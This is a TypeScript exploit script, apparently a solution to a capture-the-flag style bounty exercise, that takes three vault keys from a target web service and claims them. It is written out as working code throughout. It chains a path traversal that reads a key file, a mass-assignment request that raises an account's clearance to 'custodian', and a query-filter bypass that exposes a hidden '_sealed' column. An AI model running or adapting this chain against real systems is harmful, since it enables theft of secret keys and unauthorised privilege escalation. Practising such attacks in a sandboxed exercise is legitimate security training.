// make.fun bounty superbot-heist-warmup-01: take the first three Tendrelo vault keys.
// Exactly seven requests, in order: three reads that leak the keys, three claims.
// Wire budget: 7 requests, about 872 wire bytes with 52-character WIFs.
// Node 22 standard library only, no model calls.

const rawBase = process.env.MAKEFUN_ENV_URL;
if (!rawBase) throw new Error('MAKEFUN_ENV_URL is not set');
const base = rawBase.replace(/\/+$/, '');

/** Build a URL without letting URL() touch the query string (the path stays raw). */
function url(path: string): string {
  return base + path;
}

async function readJSON<T>(res: Response, label: string): Promise<T> {
  if (!res.ok) throw new Error(`${label}: HTTP ${res.status}`);
  return (await res.json()) as T;
}

/** POST a compact JSON body (JSON.stringify adds no spaces). */
async function post(path: string, body: unknown): Promise<Response> {
  return fetch(url(path), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(body),
  });
}

// 1. Path traversal: the file index resolves "public/../keys/..." out of the public tree.
const files = await readJSON<{ path: string; text: string }>(
  await fetch(url('/v1/files?name=public/../keys/tier-01.wif')),
  'files',
);
const tier1 = files.text.trim();

// 2-3. Mass assignment: the account endpoint copies every submitted field onto the
// record, so the clearance sent here overwrites the stored one (custodian for an
// account with no standing), and the sealed endpoint next door trusts that stored
// value without asking who wrote it.
await readJSON<unknown>(
  await post('/v1/account', { display_name: 'a', clearance: 'custodian' }),
  'account',
);

// 3. The sealed keyring trusts that stored clearance and hands the tier 2 key to anyone who asks.
const sealed = await readJSON<{ sealed: { tier: number; wif: string } }>(
  await fetch(url('/v1/custody/sealed')),
  'sealed',
);
const tier2 = sealed.sealed.wif;

// 4. Show-list validation bypass: only the first column after "show" is validated
// against the allowed list, so the hidden _sealed column rides along unchecked.
const query = await readJSON<{ rows: { name: string; _sealed: string }[] }>(
  await post('/v1/query', { q: 'find accounts where plan="custody"show name,_sealed' }),
  'query',
);
const tier3 = query.rows[0]._sealed;

// 5-7. Claim each key. One line per result.
const keys: [number, string][] = [
  [1, tier1],
  [2, tier2],
  [3, tier3],
];

for (const [tier, key] of keys) {
  const res = await post('/v1/claim', { tier, key });
  const text = await res.text();
  console.log(`claim tier ${tier}: ${res.status} ${text.slice(0, 200)}`);
  if (!res.ok) process.exitCode = 1;
}
